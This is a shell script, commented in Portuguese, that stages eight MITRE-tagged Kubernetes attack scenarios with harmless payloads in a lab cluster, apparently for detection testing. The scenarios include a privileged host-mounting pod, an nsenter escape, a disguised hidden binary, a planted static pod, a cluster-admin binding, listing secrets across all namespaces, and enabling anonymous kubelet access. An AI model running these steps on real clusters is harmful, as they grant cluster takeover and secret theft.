#!/bin/sh
# Cenários de ataque no cluster de laboratório. Tudo inofensivo: os "programas"
# são cópias do busybox e os comandos só dormem ou imprimem texto.
#
#   K1  pod privilegiado, com os processos e a raiz da máquina (T1610, T1611)
#   K2  fuga: de dentro do K1, um processo entra no espaço de montagem do nó (T1611)
#   K3  programa novo em pasta oculta de um pod comum (T1105)
#   K4  manifesto de pod estático plantado no nó (T1543)
#   K5  comando executado em pod pelo servidor da API (T1609)
#   K6  conta de serviço com papel de administrador do cluster (T1098)
#   K7  segredos listados com a credencial dessa conta (T1552.007)
#   K8  kubelet configurado para aceitar pedidos sem autenticação (T1609)
set -eu
NO=${NOME:-pentefino-lab}-control-plane
k() { docker exec -i "$NO" kubectl --kubeconfig /etc/kubernetes/admin.conf "$@"; }
ok() { echo "ok  $*"; }

k get namespace loja >/dev/null 2>&1 || k create namespace loja >/dev/null
k -n loja get pod site >/dev/null 2>&1 || k -n loja run site --image=nginx:1.29-alpine --image-pull-policy=Never >/dev/null
k -n loja wait --for=condition=Ready pod/site --timeout=120s >/dev/null

# K1
k apply -f - >/dev/null <<'YAML'
apiVersion: v1
kind: Pod
metadata:
  name: pentefino-lab-priv
  namespace: loja
spec:
  hostPID: true
  containers:
    - name: ferramenta
      image: alpine:3.22
      imagePullPolicy: Never
      command: ["sleep", "86400"]
      securityContext:
        privileged: true
      volumeMounts:
        - name: maquina
          mountPath: /maquina
  volumes:
    - name: maquina
      hostPath:
        path: /
YAML
k -n loja wait --for=condition=Ready pod/pentefino-lab-priv --timeout=120s >/dev/null
ok "K1 pod loja/pentefino-lab-priv privilegiado, com hostPID e a raiz do nó montada"

# K2: nsenter para o espaço de montagem do PID 1 do nó; o processo fica no grupo do contêiner
k -n loja exec pentefino-lab-priv -- sh -c 'nohup nsenter -t 1 -m -- sleep 86399 >/dev/null 2>&1 &'
ok "K2 processo do pod rodando no espaço de montagem do nó (nsenter -t 1 -m)"

# K3
k -n loja exec site -- sh -c 'mkdir -p /tmp/.cache && cp /bin/busybox /tmp/.cache/kworker && chmod 755 /tmp/.cache/kworker'
ok "K3 programa /tmp/.cache/kworker criado no pod loja/site"

# K4
docker exec -i "$NO" sh -c 'cat > /etc/kubernetes/manifests/pentefino-lab-estatico.yaml' <<'YAML'
apiVersion: v1
kind: Pod
metadata:
  name: pentefino-lab-estatico
  namespace: kube-system
spec:
  hostNetwork: true
  containers:
    - name: agente
      image: alpine:3.22
      imagePullPolicy: Never
      command: ["sleep", "86400"]
      volumeMounts:
        - name: etc
          mountPath: /maquina-etc
  volumes:
    - name: etc
      hostPath:
        path: /etc
YAML
ok "K4 manifesto /etc/kubernetes/manifests/pentefino-lab-estatico.yaml"

# K5
k -n loja exec site -- sh -c 'id; cat /etc/hostname' >/dev/null
ok "K5 kubectl exec em loja/site"

# K6
k -n loja create serviceaccount pentefino-lab >/dev/null 2>&1 || true
k create clusterrolebinding pentefino-lab-admin --clusterrole=cluster-admin --serviceaccount=loja:pentefino-lab >/dev/null 2>&1 || true
ok "K6 vínculo pentefino-lab-admin: cluster-admin para a conta de serviço loja/pentefino-lab"

# K7
TOKEN=$(k -n loja create token pentefino-lab)
docker exec -i "$NO" kubectl --kubeconfig /dev/null --server https://127.0.0.1:6443 --insecure-skip-tls-verify --token "$TOKEN" get secrets --all-namespaces >/dev/null
ok "K7 segredos de todos os espaços listados com o token da conta de serviço"

# K8: só o arquivo muda; o kubelet não é reiniciado
docker exec "$NO" sh -c 'cp -n /var/lib/kubelet/config.yaml /var/lib/kubelet/config.yaml.pentefino-lab; sed -i "/^  anonymous:/{n;s/enabled: false/enabled: true/}; s/^  mode: Webhook/  mode: AlwaysAllow/" /var/lib/kubelet/config.yaml'
ok "K8 /var/lib/kubelet/config.yaml com acesso anônimo e autorização AlwaysAllow"
sleep 8   # o kubelet sobe o pod estático e a auditoria grava
